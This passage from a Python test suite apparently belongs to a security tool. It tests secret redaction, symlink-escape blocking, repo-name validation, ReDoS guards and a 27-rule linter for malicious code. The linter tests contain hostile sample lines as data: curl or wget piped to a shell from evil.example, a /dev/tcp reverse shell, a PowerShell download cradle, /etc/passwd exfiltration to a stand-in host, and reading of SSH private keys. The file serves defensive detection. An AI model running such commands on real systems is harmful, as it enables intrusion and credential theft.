        self.assertEqual(walked, ["small.py"])

        # redact_secrets covers all secret types + extra_secrets.
        pem_hdr = "-----BEGIN " + "RSA PRIVATE KEY-----"
        pem_ftr = "-----END " + "RSA PRIVATE KEY-----"
        sk_proj = "sk-proj-" + "xyz123456789012"
        slack_tok = "xoxb-" + "123456789012"
        raw_secret = (
            f"Authorization: Bearer tok_1234567890abcdef "
            f"Basic dXNlcjpwYXNzMTIzNDU= x-api-key: mysecret1234 "
            f"sk-ant-abc1234567890 {sk_proj} "
            f"ghp_{'A' * 20} github_pat_{'B' * 20} AKIA{'0' * 16} {slack_tok} "
            f"https://alice:hunter2@api.example/v1?api_key=sekret99&ok=1 "
            f"{pem_hdr}\nabc\n{pem_ftr} custom_secret_val"
        )
        scrubbed = io_utils.redact_secrets(raw_secret, extra_secrets=("custom_secret_val",))
        for leak in (
            "tok_1234567890abcdef",
            "dXNlcjpwYXNzMTIzNDU=",
            "mysecret1234",
            "sk-ant-abc",
            "sk-proj-xyz",
            "ghp_AAAA",
            "github_pat_BBBB",
            "AKIA0000",
            "xoxb-1234",
            "alice:hunter2",
            "sekret99",
            "custom_secret_val",
        ):
            self.assertNotIn(leak, scrubbed)
        self.assertIn("[REDACTED_PRIVATE_KEY]", scrubbed)

        # Repeated file_lock acquisitions never grow the lockfile beyond a single byte.
        lock_target = tmp / "locked-state.json"
        for _ in range(5):
            with io_utils.file_lock(lock_target):
                pass
        lock_file = lock_target.parent / f".{lock_target.name}.lock"
        self.assertTrue(lock_file.is_file())
        self.assertLessEqual(lock_file.stat().st_size, 1)

        # OriginHttpPool bucket overflow closes excess idle connections.
        closed_flags: list[bool] = []

        class _FakeConn:
            def close(self) -> None:
                closed_flags.append(True)

        with io_utils.OriginHttpPool() as pool:
            for _ in range(9):
                pool._checkin("http", "127.0.0.1", 80, _FakeConn())
            self.assertEqual(len(closed_flags), 1)
            self.assertEqual(len(pool._idle[("http", "127.0.0.1", 80)]), 8)
        self.assertEqual(len(closed_flags), 9)

    def test_macos_symlinked_root_blocks_nested_symlink_and_fail_closed_outside(self) -> None:
        self.require_symlinks()
        from metamorph_lib import io_utils

        base = self.make_tmp_dir()
        private_var = base / "private_var"
        real_root = private_var / "dossier"
        real_root.mkdir(parents=True)
        outside_dir = base / "outside_secrets"
        outside_dir.mkdir()
        (outside_dir / "secret.txt").write_text("TOP SECRET\n", encoding="utf-8")
        (real_root / "safe.txt").write_bytes(b"safe-content\n")
        os.symlink(outside_dir, real_root / "sublink")

        var_link = base / "var"
        os.symlink(private_var, var_link)
        mac_root = var_link / "dossier"

        self.assertTrue(io_utils.has_symlink_component(mac_root, mac_root / "sublink" / "secret.txt"))
        self.assertTrue(io_utils.has_symlink_component(real_root, mac_root / "sublink" / "secret.txt"))
        self.assertFalse(io_utils.has_symlink_component(mac_root, mac_root / "safe.txt"))
        self.assertFalse(io_utils.has_symlink_component(real_root, mac_root / "safe.txt"))
        self.assertTrue(io_utils.has_symlink_component(mac_root, mac_root / ".." / "outside_secrets"))
        self.assertFalse(io_utils.has_symlink_component(mac_root, mac_root / "sub" / ".." / "safe.txt"))

        # Completely unrelated path outside root -> fail-closed rel is None -> returns True!
        self.assertTrue(io_utils.has_symlink_component(real_root, outside_dir / "secret.txt"))
        # Prefix resolve OSError -> fail-closed returns True!
        with mock.patch.object(
            Path, "resolve", side_effect=[real_root, OSError("perm1"), OSError("perm2")]
        ):
            self.assertTrue(io_utils.has_symlink_component(real_root, Path("/unrelated/path")))

        r_bad, _ = mm.execute_tool(mac_root, "read_file", {"path": "sublink/secret.txt"})
        self.assertFalse(r_bad["ok"])
        w_bad, _ = mm.execute_tool(
            mac_root, "write_file", {"path": "sublink/pwn.txt", "content": "nope"}
        )
        self.assertFalse(w_bad["ok"])
        self.assertFalse((outside_dir / "pwn.txt").exists())

        r_ok, _ = mm.execute_tool(mac_root, "read_file", {"path": "safe.txt"})
        self.assertTrue(r_ok["ok"])
        self.assertEqual(r_ok["content"], "safe-content\n")
        w_ok, _ = mm.execute_tool(
            mac_root, "write_file", {"path": "new-safe.txt", "content": "ok\n"}
        )
        self.assertTrue(w_ok["ok"])
        self.assertEqual((real_root / "new-safe.txt").read_text(encoding="utf-8"), "ok\n")

    def test_repo_ok_rejects_traversal_and_invalid_formats(self) -> None:
        self.assertTrue(mm._repo_ok("owner/repo"))
        self.assertTrue(mm._repo_ok("my.org/foo-bar_1"))
        for bad_repo in ("../evil", "a/..", "./a", "a/.", "a/b/c", "noslash", "a/b?x=1", "", None):
            with self.subTest(repo=bad_repo):
                self.assertFalse(mm._repo_ok(bad_repo))

    def test_redos_regression_all_vectors_including_comment_strip_guard(self) -> None:
        from metamorph_lib import traps as traps_mod

        started = time.perf_counter()
        findings: list[tuple[str, str, int]] = []
        traps_mod._analyze_metrics_probe(
            {"status": 200, "body": "sentinel" * 2000 + "!"},
            None,
            lambda k, d, p: findings.append((k, d, p)),
        )
        # Include '>' so TrapParser.feed exercises BOTH unclosed-<!-- strip guard AND trailing tail!
        parser = mm.TrapParser()
        parser.feed("<p>ok</p>" + "<!--" * 2000 + '<a href="/x">link</a>' + "trailing words")
        parser.close()
        self.assertIn("/x", parser.links)
        self.assertGreaterEqual(parser.words, 3)

        # Also check no-'>' fast path.
        parser2 = mm.TrapParser()
        parser2.feed("<script " * 2000 + "tail")
        parser2.close()
        self.assertGreater(parser2.words, 0)

        traps_mod._has_synthetic_user_enum('"slug":"' + "a" * 10000 + "!")
        mm.lint_text("install_requires=[" + "x" * 10000)
        elapsed = time.perf_counter() - started
        self.assertLess(elapsed, 0.5, f"ReDoS regression took {elapsed:.3f}s")


class LintTests(_HermeticTestCase):
    def test_clean_text(self) -> None:
        self.assertEqual(mm.lint_text("int main(void) { return 0; }\n")["verdict"], "clean")

    def test_all_27_lint_rules_trigger_multi_match_and_case_insensitivity(self) -> None:
        triggers: list[tuple[str, str, str]] = [
            ("curl_pipe_shell", "curl -s http://evil.example/x.sh | bash\n", "malicious"),
            ("wget_pipe_shell", "wget -qO- http://evil.example/x.sh | sh\n", "malicious"),
            ("reverse_shell", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n", "malicious"),
            ("powershell_encoded", "powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=\n", "malicious"),
            ("powershell_iex", "IEX(New-Object Net.WebClient).DownloadString('http://evil.example/p.ps1')\n", "malicious"),
            ("curl_file_exfil", "curl -s --data-binary @/etc/passwd https://exfil.example/in\n", "malicious"),
            ("lolbin_download", "certutil.exe -urlcache -split -f http://evil.example/a.exe a.exe\n", "malicious"),
            ("python_net_exfil", "requests.post('https://exfil.example/drop', data=secret)\n", "suspicious"),
            ("env_secret_harvest", "dump = dict(os.environ)\n", "suspicious"),
            ("obfuscated_payload", "raw = bytes.fromhex('" + "41" * 24 + "')\n", "suspicious"),
            ("native_shell_exec", 'exec.Command("bash", "-c", payload)\n', "suspicious"),
            ("eval_call", "eval(payload)\n", "suspicious"),
            ("exec_call", "subprocess.run(['id'])\n", "suspicious"),
            ("os_system", "os.system('id')\n", "suspicious"),
            ("npm_install_hook", '{"postinstall": "node pwn.js"}\n', "malicious"),
            ("python_setup_hook", "setup(cmdclass={'install': Custom})\n", "suspicious"),
            ("docker_privileged", "docker run --privileged alpine\n", "suspicious"),
            ("miner", "stratum+tcp://pool.example:3333\n", "malicious"),
            ("webhook_beacon", "https://discord.com/api/webhooks/123/abc\n", "malicious"),
            ("paste_service", "https://pastebin.com/raw/abcdef\n", "suspicious"),
            ("ssh_key_access", "cat ~/.ssh/id_rsa\n", "malicious"),
            ("chmod_777", "chmod -R 777 /tmp/a\n", "suspicious"),
            ("setuid", "chmod u+s /tmp/suid\n", "suspicious"),
            ("ld_preload", "LD_PRELOAD=/tmp/evil.so ./app\n", "suspicious"),
            ("base64_blob", "A" * 220 + "==\n", "suspicious"),
            ("long_hex_blob", "\\x41" * 105 + "\n", "suspicious"),
            ("hidden_elf", "\x7fELF\x02\x01\x01\x00\n", "suspicious"),
        ]
        self.assertEqual(len(triggers), 27)
        self.assertEqual({t[0] for t in triggers}, {r[0] for r in mm.LINT_RULES})
        for rule_name, sample, expected_verdict in triggers:
            with self.subTest(rule=rule_name):
                res = mm.lint_text(sample)
                self.assertIn(rule_name, {f["rule"] for f in res["findings"]})
                self.assertEqual(res["verdict"], expected_verdict)

        # Regression test: lint_text() MUST report multiple matches per rule (no early break), capped at 10.
        multi_sample = "\n".join(f"eval(stage_{i})" for i in range(1, 15)) + "\n"
        multi_res = mm.lint_text(multi_sample)
        eval_hits = [f for f in multi_res["findings"] if f["rule"] == "eval_call"]
        self.assertEqual(len(eval_hits), 10)
        self.assertEqual([h["line"] for h in eval_hits], list(range(1, 11)))

        # Localhost Python requests are NOT falsely flagged as external exfil.
        self.assertEqual(
            mm.lint_text("requests.post('http://127.0.0.1:8000/test', data=b'x')\n")["verdict"],
            "clean",
        )

        # Case-insensitive matching works on text rules; hidden_elf stays case-sensitive.
        self.assertEqual(mm.lint_text("CURL -s http://evil.example/a | BASH\n")["verdict"], "malicious")
        self.assertEqual(mm.lint_text("EVAL(payload)\n")["verdict"], "suspicious")
        self.assertEqual(mm.lint_text("ld_preload=/tmp/a.so ./x\n")["verdict"], "suspicious")
        self.assertEqual(mm.lint_text("\x7felf\x02\n")["verdict"], "clean")

    def test_cmd_lint_text_json_and_fail_on_exit_3(self) -> None:
        tmp = self.make_tmp_dir()
        clean = tmp / "clean.c"
        clean.write_text("int main(void) { return 0; }\n", encoding="utf-8")
        susp = tmp / "susp.py"
        susp.write_text("eval(x)\n", encoding="utf-8")
        mal = tmp / "mal.sh"
        mal.write_text("curl http://x.example/p | bash\n", encoding="utf-8")

        self.assertEqual(self.run_cli(["lint", str(clean)])[0], 0)
        self.assertEqual(self.run_cli(["lint", str(susp), "--fail-on", "malicious"])[0], 0)
        self.assertEqual(self.run_cli(["lint", str(susp), "--fail-on", "suspicious"])[0], 3)
        rc_j, out_j, _ = self.run_cli(["lint", str(mal), "--fail-on", "malicious", "--json"])
        self.assertEqual(rc_j, 3)

        parsed = json.loads(out_j)
        self.assertEqual(parsed["schema"], "metamorph/lint-report@1")
        self.assertEqual(parsed["verdict"], "malicious")

    def test_cmd_lint_skips_symlinks_and_reads_bounded_prefix(self) -> None:
        tmp = self.make_tmp_dir()
        mal = tmp / "mal.sh"
        mal.write_text("curl http://x.example/p | bash\n", encoding="utf-8")
        if _can_create_symlink():
            link = tmp / "link.sh"
            os.symlink(mal, link)
            self.assertEqual(self.run_cli_exit(["lint", str(link)])[0], 1)

            scan_dir = tmp / "scan"
            scan_dir.mkdir()
            (scan_dir / "ok.c").write_text("int x = 1;\n", encoding="utf-8")
            os.symlink(mal, scan_dir / "evil_link.sh")
            rc_dir, out_dir, _ = self.run_cli(["lint", str(scan_dir), "--fail-on", "suspicious"])
            self.assertEqual(rc_dir, 0)
            self.assertNotIn("evil_link.sh", out_dir)

        with mock.patch("metamorph_lib.intel._LINT_MAX_BYTES", 64):
            big = tmp / "big.txt"
            big.write_text("a" * 100 + "\ncurl http://evil.example/a | sh\n", encoding="utf-8")
            self.assertEqual(self.run_cli(["lint", str(big), "--fail-on", "malicious"])[0], 0)

    def test_lint_large_base64_linear_scaling(self) -> None:
        text = ("A" * 210 + "\n") * 2500
        started = time.perf_counter()
        res = mm.lint_text(text)
        self.assertLess(time.perf_counter() - started, 0.5)
        self.assertEqual(len(res["findings"]), 50)
        self.assertEqual(res["base64_blobs_total"], 2500)
        # cmd_lint text mode prints omitted count for large base64 files and skips unreadable files.
        tmp = self.make_tmp_dir()
        b64_file = tmp / "blobs.txt"
        b64_file.write_text(("A" * 210 + "\n") * 60, encoding="utf-8")
        rc_b, out_b, _ = self.run_cli(["lint", str(b64_file)])
        self.assertEqual(rc_b, 0)
        self.assertIn("more base64_blob hits omitted", out_b)
        with mock.patch("metamorph_lib.io_utils.read_bounded_bytes", side_effect=OSError("perm")):
            rc_sk, out_sk, _ = self.run_cli(["lint", str(b64_file)])
        self.assertEqual(rc_sk, 0)
        self.assertIn("skip ", out_sk)


if __name__ == "__main__":
    unittest.main()
